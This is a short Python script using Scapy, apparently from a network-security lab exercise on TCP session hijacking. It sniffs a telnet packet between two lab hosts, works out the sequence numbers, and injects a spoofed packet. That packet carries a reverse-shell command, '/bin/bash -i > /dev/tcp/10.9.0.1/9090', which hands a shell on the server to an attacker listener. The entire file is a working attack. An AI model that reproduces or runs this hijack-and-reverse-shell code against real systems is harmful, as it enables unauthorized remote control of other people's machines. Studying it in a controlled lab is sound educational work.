#!/usr/bin/env python3
"""任务 4:通过会话劫持建立反向 shell
先在 attacker 上 nc -lnv 9090 监听,再运行本脚本并到 telnet 窗口按回车。
"""

from scapy.all import *

SERVER = "10.9.0.5"
CLIENT = "10.9.0.7"
IFACE = conf.route.route(SERVER)[0]
CMD = b"/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\n"

print("listening on", IFACE, "-- 现在去 telnet 窗口按一下回车")

pkt = sniff(iface=IFACE,
            filter=f"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23",
            count=1)[0]

sport = pkt[TCP].sport
seq = pkt[TCP].seq + len(pkt[TCP].payload)
ack = pkt[TCP].ack
print(f"sport={sport} seq={seq} ack={ack}")

send(IP(src=CLIENT, dst=SERVER) /
     TCP(sport=sport, dport=23, flags="PA", seq=seq, ack=ack) / CMD,
     verbose=0)
print("reverse shell command injected")
